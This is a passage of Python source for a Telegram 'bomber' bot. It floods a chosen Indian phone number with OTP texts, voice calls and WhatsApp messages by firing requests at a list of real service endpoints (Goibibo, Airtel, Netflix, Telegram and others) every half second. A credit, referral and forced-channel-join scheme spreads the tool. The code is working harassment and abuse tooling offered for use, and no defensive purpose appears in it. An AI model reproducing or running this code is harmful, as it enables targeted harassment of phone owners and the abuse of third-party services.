        "url": lambda p: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}",
        "headers": {
            "User-Agent": _UA,
        },
    },

    # ── NEW WORKING APIs FROM TEST (Goibibo Voice, Smytten, etc.) ──
    {
        "name": "Goibibo Voice Call",
        "method": "POST",
        "url": "https://www.goibibo.com/user/voice-otp/generate/",
        "headers": {"Content-Type": "application/json", "User-Agent": _UA},
        "json": lambda p: {"phone": p}
    },
    {
        "name": "Smytten SMS",
        "method": "POST",
        "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode",
        "headers": {"Content-Type": "application/json", "User-Agent": _UA},
        "json": lambda p: {"phone": p, "email": "test@example.com"}
    },
    {
        "name": "Wellness Forever SMS",
        "method": "POST",
        "url": "https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": _UA},
        "data": lambda p: f"method=firstRegisterApi&data={{\"customerMobile\":\"{p}\",\"generateOtp\":\"true\"}}"
    },
    {
        "name": "A23 Games SMS",
        "method": "POST",
        "url": "https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2",
        "headers": {"Content-Type": "application/json", "User-Agent": _UA},
        "json": lambda p: {"mobile": p, "device_id": "android123", "model": "Google,Android SDK built for x86,10"}
    },
    {
        "name": "Airtel Thanks SMS",
        "method": "POST",
        "url": "https://www.airtel.in/thanksapp/api/v1/otp/generate",
        "headers": {"Content-Type": "application/json", "User-Agent": _UA},
        "json": lambda p: {"msisdn": p, "channel": "SMS"}
    },
    {
        "name": "Netflix SMS",
        "method": "POST",
        "url": "https://www.netflix.com/in/login/otp",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": _UA},
        "data": lambda p: f"phone={p}&send=true"
    },
    {
        "name": "Telegram SMS",
        "method": "POST",
        "url": "https://my.telegram.org/auth/send_password",
        "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": _UA},
        "data": lambda p: f"phone={p}"
    },
]


# ══════════════════════════════════════════════════════════════
#  BOMB RUNNER
# ══════════════════════════════════════════════════════════════

_TIMEOUT = aiohttp.ClientTimeout(total=300)


async def _fire_one(session: aiohttp.ClientSession, api: dict, number_300: str) -> bool:
    try:
        url = api["url"](number_300) if callable(api["url"]) else api["url"]
        headers = {
            k: (v(number_300) if callable(v) else v)
            for k, v in api.get("headers", {}).items()
        }
        method = api["method"].upper()

        if method == "GET":
            async with session.get(url, headers=headers, timeout=_TIMEOUT, ssl=False) as r:
                return r.status in (200, 201, 202, 204)

        json_body = api.get("json")
        data_body = api.get("data")

        if json_body is not None:
            body = json_body(number_300)
            async with session.post(url, json=body, headers=headers, timeout=_TIMEOUT, ssl=False) as r:
                return r.status in (200, 201, 202, 204)

        if data_body is not None:
            raw = data_body(number_300)
            async with session.post(url, data=raw, headers=headers, timeout=_TIMEOUT, ssl=False) as r:
                return r.status in (200, 201, 202, 204)

        async with session.post(url, headers=headers, timeout=_TIMEOUT, ssl=False) as r:
            return r.status in (200, 201, 202, 204)

    except Exception:
        return False


async def run_bomb_round(number_10: str) -> dict:
    """Fire all APIs once concurrently. Returns {hits, misses}."""
    async with aiohttp.ClientSession() as session:
        results = await asyncio.gather(
            *[_fire_one(session, api, number_10) for api in BOMB_APIS],
            return_exceptions=True,
        )
    hits   = sum(1 for r in results if r is True)
    misses = len(results) - hits
    return {"hits": hits, "misses": misses, "total": len(results)}


async def call_railway_stop(number_10: str):
    """Tell the Railway service to stop bombing this number."""
    try:
        url = f"https://worker-production-e1f9.up.railway.app/stop_by_phone?phone={number_10}"
        async with aiohttp.ClientSession() as s:
            async with s.get(url, timeout=_TIMEOUT, ssl=False):
                pass
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
#  DATABASE (embedded — no separate file needed)
# ══════════════════════════════════════════════════════════════

async def init_db():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("""
            CREATE TABLE IF NOT EXISTS users (
                user_id        INTEGER PRIMARY KEY,
                username       TEXT,
                full_name      TEXT,
                credits        INTEGER DEFAULT 5,
                is_banned      INTEGER DEFAULT 0,
                referred_by    INTEGER DEFAULT NULL,
                referral_count INTEGER DEFAULT 0,
                joined_at      TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                daily_credits  INTEGER DEFAULT 5
            )
        """)
        for col, defn in [
            ("referred_by",    "INTEGER DEFAULT NULL"),
            ("referral_count", "INTEGER DEFAULT 0"),
            ("daily_credits",  "INTEGER DEFAULT 5"),
        ]:
            try:
                await db.execute(f"ALTER TABLE users ADD COLUMN {col} {defn}")
            except Exception:
                pass
        await db.execute("""
            CREATE TABLE IF NOT EXISTS admins (
                user_id   INTEGER PRIMARY KEY,
                added_by  INTEGER,
                added_at  TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS force_channels (
                id       INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE,
                link     TEXT,
                label    TEXT
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS tasks (
                id               INTEGER PRIMARY KEY AUTOINCREMENT,
                title            TEXT,
                channel_username TEXT UNIQUE,
                channel_link     TEXT,
                reward_credits   INTEGER DEFAULT 1,
                is_active        INTEGER DEFAULT 1,
                created_at       TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS task_completions (
                id         INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id    INTEGER,
                task_id    INTEGER,
                done_at    TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                UNIQUE(user_id, task_id)
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS bomb_history (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id     INTEGER,
                target      TEXT,
                rounds      INTEGER,
                hits        INTEGER,
                duration_s  INTEGER,
                status      TEXT,
                bombed_at   TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        # Settings table
        await db.execute("""
            CREATE TABLE IF NOT EXISTS bot_settings (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        """)
        # Insert default settings
        defaults = {
            "daily_credits": "5",
            "minutes_per_credit": "10",
            "referral_bonus": "3",
            "default_credits": "5",
            "start_message": "",
            "start_video": "",
            "prefix": "",
            "suffix": "",
            "dm_lock": "false",
            "dm_group_link": "",
            "owner_id": str(OWNER_ID),
            "owner_username": OWNER_USERNAME,
            "update_channel": UPDATE_CHANNEL,
            "join_channel": JOIN_CHANNEL,
            "developer_link": DEVELOPER_LINK,
        }
        for key, val in defaults.items():
            await db.execute("INSERT OR IGNORE INTO bot_settings (key, value) VALUES (?, ?)", (key, val))
        
        # Redeem codes table
        await db.execute("""
            CREATE TABLE IF NOT EXISTS redeem_codes (
                code TEXT PRIMARY KEY,
                credits INTEGER,
                max_uses INTEGER DEFAULT 1,
                used_count INTEGER DEFAULT 0,
                created_by INTEGER,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS redeem_usage (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                code TEXT,
                user_id INTEGER,
                used_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                FOREIGN KEY(code) REFERENCES redeem_codes(code)
            )
        """)
        
        for ch in DEFAULT_FORCE_JOIN_CHANNELS:
            await db.execute(
                "INSERT OR IGNORE INTO force_channels (username,link,label) VALUES (?,?,?)",
                (ch["username"], ch["link"], ch["label"])
            )
        await db.commit()


async def _one(sql, params=()):
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute(sql, params) as c:
            return await c.fetchone()


async def _exec(sql, params=()):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(sql, params)
        await db.commit()


async def _all(sql, params=()):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute(sql, params) as c:
            return await c.fetchall()


async def db_get_user(uid):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM users WHERE user_id=?", (uid,)) as c:
            return await c.fetchone()


async def db_register(uid, username, full_name, referred_by=None):
    row = await _one("SELECT 1 FROM users WHERE user_id=?", (uid,))
    daily = await db_get_setting("daily_credits", "5")
    if not row:
        await _exec(
            "INSERT INTO users (user_id,username,full_name,credits,daily_credits,referred_by) VALUES (?,?,?,?,?,?)",
            (uid, username or "", full_name or "", int(daily), int(daily), referred_by)
        )
        return True
    await _exec("UPDATE users SET username=?,full_name=? WHERE user_id=?",
                (username or "", full_name or "", uid))
    return False


async def db_process_referral(new_uid, ref_uid):
    bonus = await db_get_setting("referral_bonus", "3")
    await _exec("UPDATE users SET credits=credits+?, referral_count=referral_count+1 WHERE user_id=?", (int(bonus), ref_uid))


async def db_get_credits(uid) -> int:
    r = await _one("SELECT credits FROM users WHERE user_id=?", (uid,))
    return r[0] if r else 0


async def db_set_credits(uid, amount):
    await _exec("UPDATE users SET credits=? WHERE user_id=?", (amount, uid))


async def db_add_credits(uid, amount):
    await _exec("UPDATE users SET credits=credits+? WHERE user_id=?", (amount, uid))


async def db_get_ref_count(uid) -> int:
    r = await _one("SELECT referral_count FROM users WHERE user_id=?", (uid,))
    return r[0] if r else 0


async def db_is_banned(uid) -> bool:
    r = await _one("SELECT is_banned FROM users WHERE user_id=?", (uid,))
    return bool(r[0]) if r else False


async def db_ban(uid):
    await _exec("UPDATE users SET is_banned=1 WHERE user_id=?", (uid,))


async def db_unban(uid):
    await _exec("UPDATE users SET is_banned=0 WHERE user_id=?", (uid,))


async def db_is_admin(uid) -> bool:
    owner_id = int(await db_get_setting("owner_id", str(OWNER_ID)))
    if uid == owner_id:
        return True
    r = await _one("SELECT 1 FROM admins WHERE user_id=?", (uid,))
    return r is not None


async def db_add_admin(uid, added_by):
    await _exec("INSERT OR IGNORE INTO admins (user_id,added_by) VALUES (?,?)", (uid, added_by))


async def db_remove_admin(uid):
    await _exec("DELETE FROM admins WHERE user_id=?", (uid,))


async def db_list_admins():
    return await _all("SELECT * FROM admins")


async def db_get_all_users():
    return await _all("SELECT * FROM users")


async def db_user_count() -> int:
    r = await _one("SELECT COUNT(*) FROM users")
    return r[0] if r else 0


async def db_banned_count() -> int:
    r = await _one("SELECT COUNT(*) FROM users WHERE is_banned=1")
    return r[0] if r else 0


async def db_total_refs() -> int:
    r = await _one("SELECT SUM(referral_count) FROM users")
    return r[0] or 0


async def db_get_channels():
    return await _all("SELECT * FROM force_channels")


async def db_add_channel(username, link, label):
    await _exec("INSERT OR IGNORE INTO force_channels (username,link,label) VALUES (?,?,?)",
                (username, link, label))


async def db_remove_channel(username):
    await _exec("DELETE FROM force_channels WHERE username=?", (username,))


async def db_add_task(channel_username, channel_link, title, reward_credits):
    await _exec(
        "INSERT OR IGNORE INTO tasks (title,channel_username,channel_link,reward_credits) VALUES (?,?,?,?)",
        (title, channel_username, channel_link, reward_credits)
    )


async def db_remove_task(task_id):
    await _exec("DELETE FROM tasks WHERE id=?", (task_id,))


async def db_get_tasks():
    return await _all("SELECT * FROM tasks WHERE is_active=1 ORDER BY id")


async def db_get_all_tasks():
    return await _all("SELECT * FROM tasks ORDER BY id")


async def db_task_completed(user_id, task_id):
    row = await _one("SELECT 1 FROM task_completions WHERE user_id=? AND task_id=?", (user_id, task_id))
    return row is not None


async def db_mark_task_done(user_id, task_id):
    await _exec(
        "INSERT OR IGNORE INTO task_completions (user_id,task_id) VALUES (?,?)",
        (user_id, task_id)
    )


async def db_save_bomb(user_id, target, rounds, hits, duration_s, status):
    await _exec(
        "INSERT INTO bomb_history (user_id,target,rounds,hits,duration_s,status) VALUES (?,?,?,?,?,?)",
        (user_id, target, rounds, hits, int(duration_s), status)
    )


async def db_get_history(user_id, limit=10):
    return await _all(
        "SELECT target,rounds,hits,duration_s,status,bombed_at FROM bomb_history "
        "WHERE user_id=? ORDER BY id DESC LIMIT ?",
        (user_id, limit)
    )


# ── Settings functions ─────────────────────────────────────────
async def db_get_setting(key, default=""):
    r = await _one("SELECT value FROM bot_settings WHERE key=?", (key,))
    return r[0] if r else default


async def db_set_setting(key, value):
    await _exec("INSERT OR REPLACE INTO bot_settings (key, value) VALUES (?, ?)", (key, value))


async def db_get_all_settings():
    rows = await _all("SELECT * FROM bot_settings")
    return {r["key"]: r["value"] for r in rows}


# ── Redeem functions ───────────────────────────────────────────
async def db_create_redeem(code, credits, max_uses, created_by):
    await _exec(
        "INSERT OR REPLACE INTO redeem_codes (code, credits, max_uses, created_by) VALUES (?, ?, ?, ?)",
        (code, credits, max_uses, created_by)
    )


async def db_delete_redeem(code):
    await _exec("DELETE FROM redeem_codes WHERE code=?", (code,))


async def db_get_redeem(code):
    return await _one("SELECT * FROM redeem_codes WHERE code=?", (code,))


async def db_get_all_redeems():
    return await _all("SELECT * FROM redeem_codes ORDER BY created_at DESC")


async def db_use_redeem(code, user_id):
    await _exec(
        "UPDATE redeem_codes SET used_count = used_count + 1 WHERE code=?",
        (code,)
    )
    await _exec(
        "INSERT INTO redeem_usage (code, user_id) VALUES (?, ?)",
        (code, user_id)
    )


async def db_get_redeem_usage(code):
    return await _all("SELECT user_id, used_at FROM redeem_usage WHERE code=? ORDER BY used_at DESC", (code,))


# ── Daily reset ────────────────────────────────────────────────
async def db_reset_daily_credits():
    daily = await db_get_setting("daily_credits", "5")
    await _exec("UPDATE users SET credits = daily_credits")


async def db_get_today_report():
    return await _all("""
        SELECT u.user_id, u.username, u.full_name, 
               COUNT(b.id) as bomb_count,
               SUM(b.rounds) as total_rounds,
               SUM(b.hits) as total_hits,
               SUM(b.duration_s) as total_duration,
               u.referral_count
        FROM users u
        LEFT JOIN bomb_history b ON u.user_id = b.user_id 
            AND date(b.bombed_at) = date('now', 'localtime')
        GROUP BY u.user_id
        ORDER BY u.joined_at DESC
    """)


# ══════════════════════════════════════════════════════════════
#  BOT CONSTANTS
# ══════════════════════════════════════════════════════════════

BOMB_INTERVAL = 0.5   # seconds between rounds

(
    AWAIT_TARGET, AWAIT_COUNT,
    AWAIT_BROADCAST,
    AWAIT_GIVE_CREDITS_ID, AWAIT_GIVE_CREDITS_AMOUNT,
    AWAIT_TAKE_CREDITS_ID, AWAIT_TAKE_CREDITS_AMOUNT,
    AWAIT_ADD_ADMIN_ID, AWAIT_REMOVE_ADMIN_ID,
    AWAIT_ADD_CHANNEL, AWAIT_REMOVE_CHANNEL,
    AWAIT_BAN_ID, AWAIT_UNBAN_ID,
    AWAIT_TASK_CHANNEL, AWAIT_TASK_REWARD, AWAIT_REMOVE_TASK_ID,
    AWAIT_SET_SETTING_KEY, AWAIT_SET_SETTING_VALUE,
    AWAIT_REDEEM_CODE, AWAIT_REDEEM_CREDITS, AWAIT_REDEEM_USES,
) = range(21)

active_bombs: dict[int, asyncio.Task] = {}
_stop_signals: set[int] = set()  # user_ids that requested stop

# ══════════════════════════════════════════════════════════════
#  KEYBOARD / MESSAGE HELPERS
# ══════════════════════════════════════════════════════════════

def _btn(text, callback=None, url=None, style="primary", emoji_id=None):
    b = {"text": text}
    if callback:  b["callback_data"] = callback
    if url:       b["url"] = url
    if style:     b["style"] = style
    if emoji_id:  b["icon_custom_emoji_id"] = emoji_id
    return b


def _kb(rows):
    return json.dumps({"inline_keyboard": rows})


def q(text):
    return f"<blockquote>{text}</blockquote>"


_PARSE = dict(parse_mode=ParseMode.HTML, disable_web_page_preview=True)


async def _reply(message, text, kb=None):
    kw = dict(**_PARSE)
    if kb: kw["api_kwargs"] = {"reply_markup": kb}
    await message.reply_text(text, **kw)


async def _edit(query, text, kb=None):
    kw = dict(**_PARSE)
    if kb: kw["api_kwargs"] = {"reply_markup": kb}
    await query.edit_message_text(text, **kw)


async def _send(bot, chat_id, text, kb=None):
    kw = dict(chat_id=chat_id, text=text, **_PARSE)
    if kb: kw["api_kwargs"] = {"reply_markup": kb}
    await bot.send_message(**kw)


async def _edit_raw(bot, chat_id, msg_id, text, kb=None):
    kw = dict(chat_id=chat_id, message_id=msg_id, text=text, **_PARSE)
    if kb: kw["api_kwargs"] = {"reply_markup": kb}
    await bot.edit_message_text(**kw)


# ── Stop button ───────────────────────────────────────────────
_STOP_KB = _kb([[_btn("sᴛᴏᴘ ʙᴏᴍʙ 🛑", callback="stop_bomb", style="danger",
                       emoji_id="5260293700088511294")]])

# ══════════════════════════════════════════════════════════════
#  PHONE UTILS
# ══════════════════════════════════════════════════════════════

def parse_phone(raw: str):
    """Accept 10-digit Indian number; also strips +91/91/0 prefix."""
    n = raw.strip().replace("+", "").replace(" ", "").replace("-", "")
    if n.startswith("91") and len(n) == 12: n = n[2:]
    if n.startswith("0")  and len(n) == 11: n = n[1:]
    if len(n) == 10 and n.isdigit() and n[0] in "6789":
        return n
    return None


# ══════════════════════════════════════════════════════════════
#  FORCE-JOIN
# ══════════════════════════════════════════════════════════════

async def check_force_join(uid, bot):
    channels  = await db_get_channels()
    not_joined = []
    for ch in channels:
        try:
            m = await bot.get_chat_member(f"@{ch['username']}", uid)
            if m.status in [ChatMember.LEFT, ChatMember.BANNED]:
                not_joined.append(dict(ch))
        except TelegramError:
            not_joined.append(dict(ch))
    return not_joined


async def force_join_msg(update: Update, not_joined):
    rows = [[_btn(f"⚡ {ch['label']} ⚡", url=ch["link"], style="danger")]
            for ch in not_joined]
    rows.append([_btn("ᴠᴇʀɪꜰʏ ᴊᴏɪɴ ✅", callback="verify_join", style="success",
                      emoji_id="6240263082208140202")])
    owner = await db_get_setting("owner_username", OWNER_USERNAME)
    dev = await db_get_setting("developer_link", DEVELOPER_LINK)
    text = q(
        f"{BLOCK} <b>ᴀᴄᴄᴇss ᴅᴇɴɪᴇᴅ</b>\n{LINE}\n\n"
        f"{ANNOUNCE} ᴊᴏɪɴ ᴀʟʟ ᴄʜᴀɴɴᴇʟs ᴛᴏ ᴜsᴇ ᴛʜɪs ʙᴏᴛ.\n\n"
        f"{PIN} ᴊᴏɪɴ ᴛʜᴇɴ ᴛᴀᴘ <b>ᴠᴇʀɪꜰʏ</b>.\n\n"
        f"{LINK} ᴅᴇᴠ: <a href='{dev}'>{owner}</a>"
    )
    kb = _kb(rows)
    if update.callback_query: await _edit(update.callback_query, text, kb)
    else:                     await _reply(update.message, text, kb)


# ══════════════════════════════════════════════════════════════
#  DM LOCK CHECK
# ══════════════════════════════════════════════════════════════

async def check_dm_lock(update: Update) -> bool:
    """Returns True if DM is locked and user should be redirected."""
    if update.effective_chat.type != "private":
        return False
    dm_lock = await db_get_setting("dm_lock", "false")
    if dm_lock.lower() == "true":
        group_link = await db_get_setting("dm_group_link", "")
        if group_link:
            await _reply(update.message, q(
                f"{BLOCK} <b>ᴅᴍ ɪs ʟᴏᴄᴋᴇᴅ!</b>\n{LINE}\n\n"
                f"{LINK} ᴘʟᴇᴀsᴇ ᴜsᴇ ᴛʜᴇ ʙᴏᴛ ɪɴ ᴛʜɪs ɢʀᴏᴜᴘ:\n"
                f"<a href='{group_link}'>{group_link}</a>"
            ))
        else:
            await _reply(update.message, q(f"{BLOCK} <b>ᴅᴍ ɪs ʟᴏᴄᴋᴇᴅ!</b>"))
        return True
    return False


# ══════════════════════════════════════════════════════════════
#  HOME KEYBOARD (FIXED - async function)
# ══════════════════════════════════════════════════════════════

async def home_kb(credits, ref_cnt):
    update_channel = await db_get_setting("update_channel", UPDATE_CHANNEL)
    join_channel = await db_get_setting("join_channel", JOIN_CHANNEL)
    dev_link = await db_get_setting("developer_link", DEVELOPER_LINK)
    
    return _kb([
        [_btn("🔥 ᴍᴜʟᴛɪ ʙᴏᴍʙᴇʀ 🔥  (sᴍs + ᴡᴀ + ᴄᴀʟʟ)",
              callback="bomb_multi", style="danger",
              emoji_id="5895720492190404869")],
        [_btn(f"ᴄʀᴇᴅɪᴛs: {credits}", callback="my_credits",
              style="primary", emoji_id="5449800250032143374"),
         _btn(f"ʀᴇꜰᴇʀ ({ref_cnt})", callback="refer_info",
              style="success", emoji_id="5453957997418004470")],
        [_btn("📜 ʜɪsᴛᴏʀʏ", callback="my_history", style="primary"),
         _btn("📋 ᴛᴀsᴋs", callback="my_tasks", style="success")],
        [_btn("ᴜᴘᴅᴀᴛᴇs", url=update_channel, style="primary",
              emoji_id="5771695636411847302"),
         _btn("ᴄʜᴀɴɴᴇʟ", url=join_channel,   style="primary",
              emoji_id="6129694470637100146"),
         _btn("ᴅᴇᴠ",     url=dev_link, style="primary",
              emoji_id="4916086774649848789")],
    ])


def _home_text(user, credits, ref_cnt):
    prefix = ""  # Will be fetched dynamically in start
    suffix = ""
    start_msg = ""
    owner = "@InfinityPrimeX"
    dev = "https://t.me/InfinityPrimeX"
    minutes = "10"
    
    text = (
        f"{WAVE} <b>ʜᴇʟʟᴏ, {user.first_name}!</b>\n{LINE}\n\n"
        f"{ROCKET} <b>ᴍᴜʟᴛɪ ʙᴏᴍʙᴇʀ ʙᴏᴛ</b> {SPARKLE}\n\n"
        f"🔥 <b>sᴍs + ᴡʜᴀᴛsᴀᴘᴘ + ᴄᴀʟʟ</b> — ᴀʟʟ ᴀᴛ ᴏɴᴄᴇ!\n"
        f"{LIGHTNING} <b>{len(BOMB_APIS)} ᴀᴘɪs</b> ꜰɪʀᴇᴅ ᴘᴇʀ ʀᴏᴜɴᴅ\n\n"
        f"{GIFT} <b>ᴄʀᴇᴅɪᴛs:</b> <code>{credits}</code>  "
        f"{CLOCK} <b>1 ᴄʀᴇᴅɪᴛ = {minutes} ᴍɪɴ</b>\n"
        f"{ID_CARD} ɪᴅ: <code>{user.id}</code>  "
        f"{USERS} ʀᴇꜰs: <code>{ref_cnt}</code>\n\n"
    )
    if start_msg:
        text += f"{start_msg}\n\n"
    text += (
        f"{LINE}\n"
        f"{PENCIL} ᴅᴇᴠ: <a href='{dev}'>{owner}</a>"
    )
    if prefix:
        text = prefix + "\n" + text
    if suffix:
        text = text + "\n" + suffix
    return q(text)


# ══════════════════════════════════════════════════════════════
#  /start
# ══════════════════════════════════════════════════════════════

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_dm_lock(update):
        return
    
    user   = update.effective_user
    args   = context.args
    ref_id = None

    if args and args[0].startswith("ref_"):
        try:
            r = int(args[0].split("_")[1])
            if r != user.id: ref_id = r
        except (IndexError, ValueError):
            pass

    is_new = await db_register(user.id, user.username, user.full_name, referred_by=ref_id)

    if await db_is_banned(user.id):
        await _reply(update.message, q(f"{BLOCK} <b>ʏᴏᴜ ᴀʀᴇ ʙᴀɴɴᴇᴅ.</b>"))
        return

    # ── Process referral BEFORE force-join check so credit is never lost ──
    if is_new and ref_id:
        ref_user = await db_get_user(ref_id)
        if ref_user and not ref_user["is_banned"]:
            await db_process_referral(user.id, ref_id)
            try:
                await _send(context.bot, ref_id, q(
                    f"{GIFT} <b>ʀᴇꜰᴇʀʀᴀʟ ʙᴏɴᴜs!</b>\n{LINE}\n"
                    f"{GREEN_DOT} <a href='tg://user?id={user.id}'>{user.full_name}</a> "
                    f"ᴊᴏɪɴᴇᴅ ᴠɪᴀ ʏᴏᴜʀ ʟɪɴᴋ!\n"
                    f"{SPARKLE} <b>+{await db_get_setting('referral_bonus', '3')} ᴄʀᴇᴅɪᴛs</b> ᴀᴅᴅᴇᴅ!"
                ))
            except TelegramError: pass

    nj = await check_force_join(user.id, context.bot)
    if nj:
        await force_join_msg(update, nj)
        return

    default_credits = await db_get_setting("default_credits", "5")
    if is_new:
        await _reply(update.message, q(
            f"{PARTY} <b>ᴡᴇʟᴄᴏᴍᴇ!</b> ʏᴏᴜ ɢᴏᴛ <b>{default_credits} ꜰʀᴇᴇ ᴄʀᴇᴅɪᴛs</b>! {GIFT}\n"
            f"{LINE}\n"
            f"{GREEN_DOT} 1 ᴄʀᴇᴅɪᴛ = <b>{await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ</b> ʙᴏᴍʙɪɴɢ\n"
            f"{GIFT} ʀᴇꜰᴇʀ = <b>+{await db_get_setting('referral_bonus', '3')} ᴄʀᴇᴅɪᴛs</b> ᴘᴇʀ ꜰʀɪᴇɴᴅ!"
        ))

    credits = await db_get_credits(user.id)
    ref_cnt = await db_get_ref_count(user.id)
    await _reply(update.message, _home_text(user, credits, ref_cnt), await home_kb(credits, ref_cnt))


# ══════════════════════════════════════════════════════════════
#  CALLBACKS: verify join / back / refer / credits
# ══════════════════════════════════════════════════════════════

async def verify_join_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2 = update.callback_query
    await q2.answer("ᴄʜᴇᴄᴋɪɴɢ...")
    nj = await check_force_join(update.effective_user.id, context.bot)
    if nj: await force_join_msg(update, nj)
    else:  await _edit(q2, q(f"{GREEN_DOT} <b>ᴠᴇʀɪꜰɪᴇᴅ!</b> ᴜsᴇ /start"))


async def back_start_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2 = update.callback_query
    await q2.answer()
    user    = update.effective_user
    credits = await db_get_credits(user.id)
    ref_cnt = await db_get_ref_count(user.id)
    await _edit(q2, _home_text(user, credits, ref_cnt), await home_kb(credits, ref_cnt))


async def refer_info_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2   = update.callback_query
    await q2.answer()
    user = update.effective_user
    me   = await context.bot.get_me()
    ref_link   = f"https://t.me/{me.username}?start=ref_{user.id}"
    share_text = urllib.parse.quote(f"🚀 Use my referral link to join this bomber bot and get free credits!\n{ref_link}")
    share_url  = f"https://t.me/share/url?url={urllib.parse.quote(ref_link)}&text={share_text}"
    credits  = await db_get_credits(user.id)
    ref_cnt  = await db_get_ref_count(user.id)
    kb = _kb([
        [_btn("📤 sʜᴀʀᴇ ʟɪɴᴋ (ᴏᴘᴇɴs ᴄʜᴀᴛs)", url=share_url, style="success", emoji_id="5449800250032143374")],
        [_btn("ʜᴏᴍᴇ", callback="back_start", style="primary", emoji_id="5967822972931542886")],
    ])
    bonus = await db_get_setting("referral_bonus", "3")
    await _edit(q2, q(
        f"{GIFT} <b>ʀᴇꜰᴇʀʀᴀʟ ᴘʀᴏɢʀᴀᴍ</b>\n{LINE}\n\n"
        f"{SPARKLE} ʀᴇꜰᴇʀ ꜰʀɪᴇɴᴅ = <b>+{bonus} ᴄʀᴇᴅɪᴛs</b>\n"
        f"{GREEN_DOT} ɴᴇᴡ ᴜsᴇʀ ɢᴇᴛs <b>{await db_get_setting('default_credits', '5')} ꜰʀᴇᴇ ᴄʀᴇᴅɪᴛs</b>\n"
        f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = <b>{await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ</b>\n\n"
        f"{CHART} ʀᴇꜰs: <code>{ref_cnt}</code>  "
        f"{GIFT} ᴄʀᴇᴅɪᴛs: <code>{credits}</code>\n\n"
        f"{LINE}\n{LINK} ʏᴏᴜʀ ʟɪɴᴋ:\n<code>{ref_link}</code>"
    ), kb)


async def my_credits_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2   = update.callback_query
    await q2.answer()
    user = update.effective_user
    me   = await context.bot.get_me()
    ref_link = f"https://t.me/{me.username}?start=ref_{user.id}"
    credits  = await db_get_credits(user.id)
    ref_cnt  = await db_get_ref_count(user.id)
    kb = _kb([
        [_btn("ʀᴇꜰᴇʀ & ᴇᴀʀɴ", callback="refer_info", style="success",
              emoji_id="5449800250032143374")],
        [_btn("ʙᴜʏ ᴄʀᴇᴅɪᴛs", url=await db_get_setting("developer_link", DEVELOPER_LINK), style="primary")],
        [_btn("ʜᴏᴍᴇ", callback="back_start", style="primary", emoji_id="5967822972931542886")],
    ])
    await _edit(q2, q(
        f"{GIFT} <b>ᴄʀᴇᴅɪᴛs ᴘᴀɴᴇʟ</b>\n{LINE}\n"
        f"{ID_CARD} ɪᴅ: <code>{user.id}</code>\n"
        f"{GIFT} ᴄʀᴇᴅɪᴛs: <code>{credits}</code>\n"
        f"{USERS} ʀᴇꜰs: <code>{ref_cnt}</code>\n"
        f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = <b>{await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ</b>\n\n"
        f"{GREEN_DOT} ʀᴇꜰᴇʀ = <b>+{await db_get_setting('referral_bonus', '3')} ᴄʀᴇᴅɪᴛs</b>\n\n"
        f"{LINE}\n{LINK} ʀᴇꜰ:\n<code>{ref_link}</code>"
    ), kb)


# ══════════════════════════════════════════════════════════════
#  REDEEM CODE SYSTEM
# ══════════════════════════════════════════════════════════════

async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_authorized(update, context):
        return
    
    args = context.args
    if not args:
        await _reply(update.message, q(
            f"{GIFT} <b>ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ</b>\n{LINE}\n\n"
            f"{PENCIL} ᴜsᴀɢᴇ: <code>/redeem CODE</code>\n\n"
            f"ᴇxᴀᴍᴘʟᴇ: <code>/redeem PRIME123</code>"
        ))
        return
    
    code = args[0].upper()
    row = await db_get_redeem(code)
    
    if not row:
        await _reply(update.message, q(f"{BLOCK} <b>ɪɴᴠᴀʟɪᴅ ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ!</b>"))
        return
    
    code, credits, max_uses, used_count, created_by, created_at = row
    if used_count >= max_uses:
        await _reply(update.message, q(f"{BLOCK} <b>ᴛʜɪs ᴄᴏᴅᴇ ʜᴀs ʙᴇᴇɴ ᴇxʜᴀᴜsᴛᴇᴅ!</b>"))
        return
    
    await db_use_redeem(code, update.effective_user.id)
    await db_add_credits(update.effective_user.id, credits)
    bal = await db_get_credits(update.effective_user.id)
    await _reply(update.message, q(
